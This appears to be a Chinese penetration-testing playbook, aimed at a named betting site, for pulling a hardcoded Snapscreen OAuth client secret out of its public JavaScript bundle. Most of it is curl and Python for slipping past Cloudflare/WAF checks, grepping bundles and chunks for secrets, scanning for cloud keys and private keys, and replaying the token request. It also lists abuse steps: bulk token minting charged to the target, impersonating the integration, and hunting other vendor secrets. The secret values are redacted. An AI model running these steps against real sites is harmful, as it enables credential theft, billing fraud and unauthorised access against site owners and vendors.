# 公开前端 bundle 硬编码第三方 OAuth 客户端凭据（Snapscreen SnapOdds）——静态产物反查法

> 场景：目标 SPA（Vue2 + webpack）把服务端注入的 country config 内联进编译产物，
> 其中含第三方 SDK 的 OAuth clientId/clientSecret。**源码/sourcemap 里看不到**（构建时以占位符注入），
> 只有盯着压缩后的 `.js` 做字符串反查才能挖出来。

## 1. 结论与判据

| 观测 | 判定 |
|---|---|
| 主包 200 + `application/javascript` + 百万字节级 | 构建产物匿名可下载，配置随包下发 |
| 包内出现 `<vendor>ClientSecret` / `client_secret` / `oauth/token` 且与 `baseurl`、`clientId` 同块 | 第三方 OAuth 凭据明文泄露成立 |
| 同构建的 chunk 内有 `grant_type=anonymous` + `client_id` + `client_secret` 的 POST 构造 | 浏览器端确实用该凭据换 token ⇒ 泄露后可被任意人复刻 |
| 同一对值在 test/staging 构建中同样命中 | 跨环境复用，影响面扩大 |
| 只命中 third-party 域名、包内无云 AK/SK/私钥 | 定级停在 info-leak / medium，不要吹成云接管 |

本次实测（Betika，2026-11-12）：主包 `app.d6ea3da32ad9be4b993d.js`，2,451,656 字节；
偏移 149246 处为 `snapOdds:{baseurl:"https://api.us.snapscreen.com/oauth/token",clientId:"<CLIENT_ID>",clientSecret:"<REDACTED>"...}`。
懒加载 chunk（`83.<hash>.js`，hash 尾段 `fb70e1bb6840ffde1d`）内含：

```js
fetch('https://api.us.snapscreen.com/oauth/token', {
  method: 'POST',
  headers: {'Content-Type': 'application/x-www-form-urlencoded'},
  body: 'client_id=' + <CLIENT_ID> + '&client_secret=' + <REDACTED> + '&grant_type=anonymous'
})
```

同值在 `https://test.betika.com/en-ke/assets/app.0ddbade7ceddd23f28d9.js` 中命中 1 次。
（密钥原值不入库，见 task#38 finding_id=191。）

## 2. 前置条件

1. 目标为 webpack/vite CRA 一类 SPA，产物在 `/assets/` 或 `/static/js/`，文件名 `<name>.<hash>.js`。
2. **路径必须带正确语言前缀**（本例 `/en-ke/`），否则可能直接吃 Cloudflare WAF 403。
3. **必须带浏览器 UA**，默认 `curl/8.x` 容易吃到质询页。
4. 零 Cookie / 零 Token；全局只读 GET。
5. 执行机有系统代理时用 `--noproxy '*'`（或 Python `ProxyHandler({})`），否则拿到的可能是代理/边缘页。

## 3. 步骤

### 3.1 取当前主包名（别写死 hash）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'
B=https://<HOST>

curl -sk --noproxy '*' -H "User-Agent: $UA" $B/en-ke/ -o index.html
grep -oE '/en-ke/assets/[A-Za-z0-9._-]+\.js' index.html | sort -u
```

### 3.2 下载主包

```bash
curl -sk --noproxy '*' -H "User-Agent: $UA" -o app.js \
  -w '%{http_code} %{size_download} %{content_type}\n' \
  $B/en-ke/assets/app.<hash>.js
# 实测：200 2451656 application/javascript
```

### 3.3 按第三方特征反查配置块（核心一步）

比追 sourcemap 更稳，直接按字段名扫压缩产物：

```bash
grep -aoE '.{120}(clientSecret|client_secret|oauth/token|grant_type=anonymous|snapscreen).{200}' app.js | head -20
```

带偏移的上下文打印（确认成对出现、确认所属 config 对象）：

```bash
python3 - <<'PY'
d = open('app.js', encoding='utf-8', errors='ignore').read()
for kw in ('snapscreen', 'clientSecret', 'grant_type=anonymous', 'oauth/token'):
    i = d.find(kw)
    print('==', kw, i)
    if i > 0:
        print(d[max(0, i-900): i+700])
PY
```

### 3.4 找使用点：抽 chunk 表 + 逐 chunk 搜

主包运行时里有 `{"3":"b14d121ae8e05822b352", ...}` 形式的 id→hash 映射：

```bash
python3 - <<'PY'
import re, json
s = open('app.js', encoding='utf-8', errors='ignore').read()
cands = re.findall(r'\{[^{}]*?"\d+"\s*:\s*"[0-9a-f]{16,}"[^{}]*?\}', s)
best = max(cands, key=lambda x: len(re.findall(r'"\d+"\s*:', x)), default=None)
m = dict(re.findall(r'"(\d+)"\s*:\s*"([0-9a-f]{16,})"', best)) if best else {}
json.dump(m, open('chunks.json', 'w'))
print(len(m), list(m.items())[:5])
PY

# 逐个下载并挑出含 vendor 端点/凭据的 chunk
while read -r line; do :; done < /dev/null   # 用下面的 Python 版批量更省事
python3 - <<'PY'
import json, urllib.request
UA={'User-Agent':'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'}
op=urllib.request.build_opener(urllib.request.ProxyHandler({}))
ch=json.load(open('chunks.json'))
for cid,h in sorted(ch.items()):
    u=f'https://<HOST>/en-ke/assets/{cid}.{h}.js'
    try: b=op.open(urllib.request.Request(u,headers=UA),timeout=60).read().decode('utf-8','ignore')
    except Exception as e: print('ERR',cid,e); continue
    if 'snapscreen' in b.lower() or 'client_secret' in b.lower():
        print('HIT chunk', cid, h, len(b))
        open(f'chunk_{cid}.js','w').write(b)
PY
```

命中后在该 chunk 里读 `oauth/token` 附近的 body 拼接逻辑，确认 `grant_type=anonymous`。

### 3.5 复刻请求（可选，判断凭据是否在线有效）

```bash
curl -s -X POST https://api.us.snapscreen.com/oauth/token \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'client_id=<CLIENT_ID>' \
  --data-urlencode 'client_secret=<REDACTED>' \
  --data 'grant_type=anonymous'
```

- 200 + `access_token` → 凭据在线有效，可无限批量签发（配额/计费都记在目标头上）。
- `invalid_client` / 401 → 凭据已轮换（说明对方在某次发版修过），价值降为「历史泄露 + 旧构建仍在 CDN」。
- 注意：这是第三方域名，打点前先明确是否在授权范围内；纯静态取证不联网也能坐实泄露。

### 3.6 横向：test / staging 构建

```bash
curl -sk --noproxy '*' -H "User-Agent: $UA" \
  https://test.<HOST>/en-ke/assets/app.<test_hash>.js -o app_test.js
grep -ac 'clientSecret\|client_secret' app_test.js
```

同族环境中「构建时注入同一套 config」是常态，一处泄露往往成对出现。

## 4. 影响与后续动作

1. 以目标方身份批量换取 third-party access token → 消耗其 OCR/SnapOdds 配额，账单转嫁；也可冒充该集成做滥用（伪造请求来源画像）。
2. 顺着 `snapOdds.baseurl` 里的服务商，横向找同站其它 inlined 第三方配置（地图、风控、短信、支付、推送），同一 config 对象里常一并明文。
3. 把泄露值与服务商后台的「客户端白名单/回调/配额」对照：若支持回调域校验，还要看 `redirect_uri` 是否受限（不受限则更强）。

## 5. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| 403 / `Just a moment...` | Cloudflare 质询：换浏览器 UA + 完整 `Accept`/`Accept-Language`/`Sec-Fetch-*`，降频 |
| 403 且路径无语言前缀 | WAF 只放行 `<locale>` 前缀，把 URL 挪到 `/en-ke/assets/...` |
| 404 且体积很小 | hash 过期（发版了）。回 3.1 重新从 index.html 取 |
| 拿到 HTML 而不是 JS | 命中 SPA fallback 或质询页：校验 `content-type` 与首字节 |
| `grep` 找不到 `clientSecret` | 变量被压缩改名：改搜 `oauth/token`、`grant_type=anonymous`、服务商域名（`snapscreen`）等不可改名的字面量 |
| 只看到 `client_id` 没有 secret | 该集成可能是 public client（PKCE），此路不通，转看别家 vendor |
| 主包内无 config | 配置走独立 `config.json`/`env.js`/`/api/config`：先 `grep -oE '"/[^"]+\.json"' index.html` |
| 全超时 | 系统代理：`--noproxy '*'` 或 `ProxyHandler({})` |

## 6. 阴性对照（避免误报）

```bash
# 同目录下不存在的资源应 404 或返回 SPA HTML，而不是 200+application/javascript
curl -sk --noproxy '*' -H "User-Agent: $UA" -o /dev/null \
  -w '%{http_code} %{content_type}\n' $B/en-ke/assets/__nope__.js

# 生态自检：包内是否真有云密钥/私钥（有则升级定级，没有就停在 info-leak）
grep -aoE 'AKIA[0-9A-Z]{16}|AIza[0-9A-Za-z_\-]{35}|sk_live_[0-9a-zA-Z]{24,}|-----BEGIN [A-Z ]*PRIVATE KEY-----' app.js | sort -u
```

判定成立的最小证据链：**匿名 200 拿到主包 → 包内成对的 clientId/clientSecret 与 third-party oauth/token 同块 → 存在 anonymous 换 token 的调用点**。